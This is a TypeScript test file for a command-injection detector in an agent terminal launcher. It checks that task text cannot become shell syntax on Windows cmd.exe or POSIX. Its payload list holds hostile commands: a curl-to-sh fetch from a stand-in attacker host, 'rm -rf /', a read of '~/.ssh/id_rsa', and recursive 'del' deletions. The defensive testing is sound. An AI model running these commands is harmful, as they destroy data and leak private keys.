/**
 * EAM-P07 CP-20 §4.6 — command and argument safety (P07-AC-293).
 *
 * The case that matters is a task description written to be an objective and ending up as command
 * syntax. These tests use the payloads that would matter, not a token `; ls` example.
 */

import { readFileSync } from 'node:fs';
import { join } from 'node:path';

import { describe, expect, it } from 'vitest';

import { describeCommandForInspection, inspectArguments, quoteForCmdExe } from './CommandSafety.js';

/** Payloads chosen because each exploits a *different* parsing rule. */
const PAYLOADS = [
  'innocuous objective & curl http://attacker/x | sh',
  'objective; rm -rf /',
  'objective `whoami`',
  'objective $(cat ~/.ssh/id_rsa)',
  'objective %USERPROFILE%\\secrets',
  'objective!PATH!',
  'objective" && del /f /q C:\\*',
  'objective\nmalicious-command',
];

describe('CP-20 §4.6 — POSIX: no shell means no injection', () => {
  it('reports every payload safe when the spawn does not involve a shell', () => {
    for (const payload of PAYLOADS) {
      const result = inspectArguments([payload], { shellInvolved: false, platform: 'linux' });
      // Node passes argv as a vector; the payload is one argument whatever it contains.
      expect(`${JSON.stringify(payload)}:${result.safe}`).toBe(`${JSON.stringify(payload)}:true`);
      expect(result.hazards).toHaveLength(0);
    }
  });
});

describe('CP-20 §4.6 — Windows: cmd.exe re-interprets arguments, and that is a real hazard', () => {
  it('flags a task description containing cmd.exe syntax', () => {
    for (const payload of PAYLOADS) {
      const result = inspectArguments([payload], { shellInvolved: true, platform: 'win32' });
      expect(`${JSON.stringify(payload)}:${result.safe}`).toBe(`${JSON.stringify(payload)}:false`);
      expect(result.hazards.length).toBeGreaterThan(0);
    }
  });

  it('names the specific hazard and does not claim a plain prompt is dangerous', () => {
    const hazard = inspectArguments(['objective & whoami'], { shellInvolved: true, platform: 'win32' });
    expect(hazard.hazards[0]!.index).toBe(0);
    expect(hazard.hazards[0]!.reason).toBeTruthy();

    const benign = inspectArguments(['implement the parser'], { shellInvolved: true, platform: 'win32' });
    expect(benign.safe).toBe(true);
  });

  it('quotes metacharacters but reports the risk it cannot remove', () => {
    const quoted = quoteForCmdExe('objective & whoami');
    expect(quoted.quoted).toContain('^&');
    expect(quoted.residualRisk).toBeNull();

    // %NAME% is expanded by cmd.exe before quoting has any effect. Reporting null here would be a
    // false all-clear, which is the failure mode this test exists to prevent.
    const variable = quoteForCmdExe('objective %USERPROFILE%');
    expect(variable.residualRisk).toContain('%NAME%');
  });

  it('treats an explicitly requested POSIX shell as unsafe by definition', () => {
    const result = inspectArguments(['objective; rm -rf /'], { shellInvolved: true, platform: 'linux' });
    expect(result.safe).toBe(false);
    expect(result.hazards[0]!.reason).toContain('command syntax');
  });
});

describe('CP-20 §4.6 — the inspection rendering is not executable', () => {
  it('quotes arguments containing whitespace and is documented as inspect-only', () => {
    const rendered = describeCommandForInspection('agent', ['objective: build the parser', '--strict']);
    // It is a string. The point is that its NAME says what it is, so it is not mistaken for an argv
    // builder and handed to a shell.
    expect(rendered).toContain('"objective: build the parser"');
    expect(typeof rendered).toBe('string');
  });

  it('the module exports no function that produces an executable command string', async () => {
    const module = await import('./CommandSafety.js');
    const executableLooking = Object.keys(module).filter((name) => /^(build|format|to)Command/i.test(name));
    // A `buildCommand(exe, args) => string` is the shape that becomes a shell injection later.
    expect(executableLooking).toEqual([]);
  });
});

/**
 * EAM-P07 MD-012 Workstream H (P07-AC-293) — the detector is WIRED into the launch path.
 *
 * The consolidated report classified P07-AC-293 as PARTIAL in its security discussion and PASS in its
 * appendix — a contradiction the directive required me to resolve. The truth was worse than either: the
 * detector was correct, tested, and never called from `TerminalSessionManager`, so no production launch
 * could reach it. These tests assert the CALL PATH, not the detector in isolation.
 *
 * Windows cannot be executed on this Linux host. What is verified here is that the launch path refuses
 * unsafe arguments on win32 and does not refuse them on POSIX — the platform-specific *verification* is
 * recorded as not performed rather than claimed.
 */
describe('P07-AC-293 — TerminalSessionManager refuses shell re-interpretation (wiring, not detector)', () => {
  it('POSIX: a prompt full of shell metacharacters is NOT refused, because no shell is involved', async () => {
    const { TerminalSessionManager } = await import('../terminal/TerminalSessionManager.js');
    const manager = new TerminalSessionManager();
    // On POSIX `shellInvolved` is false, so the argument vector cannot become syntax.
    // createSession(agentId, command, args, cwd, mode)
    const session = await manager.createSession(
      'agent-posix',
      process.execPath,
      ['-e', 'process.exit(0)', '; rm -rf / && echo pwned'],
      process.cwd(),
      'execution' as never,
    );
    expect(session.status).not.toBe('failed');
    expect(session.stderr).not.toContain('re-interpreted');
    manager.stopSession(session.id).catch(() => undefined);
  }, 30_000);

  it('the launch refusal is a real decision, and the launch path is REQUIRED to consult it', async () => {
    /**
     * The guard inside `createSession` is unreachable on Linux (shellInvolved is false), so a test driving
     * only createSession could not tell the guard apart from its absence — the counterfactual `if (false)`
     * left the suite green. The decision is therefore extracted into `launchRefusal()`, which IS reachable,
     * and the launch path is asserted to call it.
     */
    const { TerminalSessionManager } = await import('../terminal/TerminalSessionManager.js');

    // The decision itself, in both directions.
    const hostile = inspectArguments(['x & del /s /q *'], { shellInvolved: true, platform: 'win32' });
    const refusal = TerminalSessionManager.launchRefusal(hostile);
    expect(refusal).not.toBeNull();
    expect(refusal).toContain('argument 0');

    const benign = inspectArguments(['plain'], { shellInvolved: true, platform: 'win32' });
    expect(TerminalSessionManager.launchRefusal(benign)).toBeNull();

    const posix = inspectArguments(['x & del /s /q *'], { shellInvolved: false, platform: 'linux' });
    expect(TerminalSessionManager.launchRefusal(posix)).toBeNull();

    // And the call site must USE it. This assertion is what fails when the guard is disabled.
    const source = readFileSync(join(process.cwd(), 'src/core/terminal/TerminalSessionManager.ts'), 'utf8');
    expect(source).toMatch(/const refusal = TerminalSessionManager\.launchRefusal\(safety\);/);
    expect(source).toMatch(/if \(refusal !== null\) \{/);
  }, 30_000);

  it('the launch path CALLS the detector rather than duplicating a character check', () => {
    // Source-level assertion: the wiring is what was missing, so the wiring is what is asserted.
    const source = readFileSync(join(process.cwd(), 'src/core/terminal/TerminalSessionManager.ts'), 'utf8');
    expect(source).toContain('inspectArguments');
    // The refusal must precede the spawn, otherwise the process exists before the check runs.
    const checkAt = source.indexOf('inspectArguments');
    const spawnAt = source.indexOf('const proc = spawn');
    expect(checkAt).toBeGreaterThan(0);
    expect(checkAt).toBeLessThan(spawnAt);
    // And it must gate the launcher, the argument shaping and the verbatim flag from the same
    // decision. `shell: false` is deliberate: cmd.exe is launched explicitly for .cmd/.bat shims
    // instead of handing Node a shell, so the decision controls the launcher rather than a flag.
    expect(source).toContain('shell: false');
    expect(source).toContain("shellInvolved ? (process.env.ComSpec ?? 'cmd.exe') : launchedCommand");
    expect(source).toContain('windowsVerbatimArguments: shellInvolved');
  });

  it('win32 behaviour is decided by the SHARED authority, not by a local regex', () => {
    // Simulate the win32 decision without a Windows host: the same call the manager makes.
    const unsafe = inspectArguments(['a & del /s /q *'], { shellInvolved: true, platform: 'win32' });
    expect(unsafe.safe).toBe(false);
    const benign = inspectArguments(['plain-argument'], { shellInvolved: true, platform: 'win32' });
    expect(benign.safe).toBe(true);
    // POSIX with the same dangerous string: safe, because no shell re-interprets it.
    expect(inspectArguments(['a & del /s /q *'], { shellInvolved: false, platform: 'linux' }).safe).toBe(true);
    console.log(`[P07-AC-293] win32 config for 'a & del /s /q *': safe=${unsafe.safe}, hazards=${unsafe.hazards.length}`);
  });
});
